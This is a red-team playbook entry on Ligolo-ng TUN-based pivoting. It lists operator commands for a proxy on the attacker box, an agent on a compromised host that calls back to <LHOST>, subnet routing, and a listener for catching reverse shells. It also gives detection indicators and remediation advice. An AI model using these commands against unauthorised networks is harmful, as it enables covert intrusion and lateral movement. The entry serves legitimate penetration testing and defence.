---
id: PIV-LIGOLO-NG
title: "Ligolo-ng TUN-Based Tunneling (Agent/Proxy VPN Pivot)"
category: tunneling-pivoting
attack: ["T1572", "T1090.001", "T1105"]
platforms: ["linux", "windows", "network"]
tags: ["ligolo-ng", "tun", "vpn-pivot", "tunneling"]
tools: ["ligolo-ng"]
risk: high
---
# Ligolo-ng TUN-Based Tunneling (Agent/Proxy VPN Pivot)

> **ATT&CK:** T1572, T1090.001, T1105 · **Category:** Tunneling & Pivoting · **Platforms:** linux, windows, network · **OPSEC risk:** high

## Overview

Ligolo-ng tunnels traffic through a userland TUN interface instead of a SOCKS proxy, so once the route is up you use nmap, Impacket or any tool against the internal subnet natively - no proxychains, and tools that break over SOCKS (SYN scans, UDP, ICMP) work normally. You run the proxy on your attack box and drop a small agent on the compromised dual-homed host, which connects back over TLS. It is the modern default when you want a clean, full-featured pivot into a reachable subnet.

## Commands

```bash
# Start the ligolo-ng proxy on the attacker box with a self-signed cert; it listens on 0.0.0.0:11601 by default.
./proxy -selfcert
# Create and bring up the ligolo TUN interface the proxy routes through.
sudo ip tuntap add user <USER> mode tun ligolo && sudo ip link set ligolo up
# On the compromised host: connect the agent back to the proxy listener (use -ignore-cert for the self-signed cert).
./agent -connect <LHOST>:11601 -ignore-cert
# In the proxy console, select the active agent session; then run 'start' to begin tunneling.
session
# Route the internal subnet through the ligolo interface - now every local tool reaches it directly.
sudo ip route add <TARGET_SUBNET> dev ligolo
# Create an agent-side listener that forwards back to you, e.g. to catch a reverse shell from inside the network.
listener_add --addr 0.0.0.0:<RPORT> --to 127.0.0.1:<LPORT> --tcp
```

## Detection & OPSEC

The agent opens an outbound TLS connection to the proxy on 11601 (default) - unusual external TLS on a non-standard port, with a self-signed cert that yields an anomalous JA3/JARM fingerprint. The agent binary is written and executed on the target (T1105) and is signatured by mainstream EDR as a hacktool, producing file-write and process-start events. Although the wire is one encrypted session, it carries full IP routing, so the pivot host appears to talk to many internal hosts/subnets - a strong fan-out indicator in NetFlow and IDS. The TUN interface is created on the attacker box, not the target, so endpoint adapter-creation telemetry mainly helps when the agent itself runs TUN mode.

## Remediation

Apply egress filtering with TLS inspection and block self-signed/untrusted certs to external destinations, especially on non-standard ports. Use application allowlisting to prevent the agent from executing and keep EDR signatures for ligolo-ng updated. Alert on anomalous outbound TLS on uncommon ports and on any single internal host initiating connections across multiple subnets. Enforce network segmentation and microsegmentation so a single pivot's reach is bounded, and monitor for unexpected new TUN/TAP adapters on endpoints.

## References

- https://attack.mitre.org/techniques/T1572/
- https://github.com/nicocha30/ligolo-ng
- https://attack.mitre.org/techniques/T1090/001/

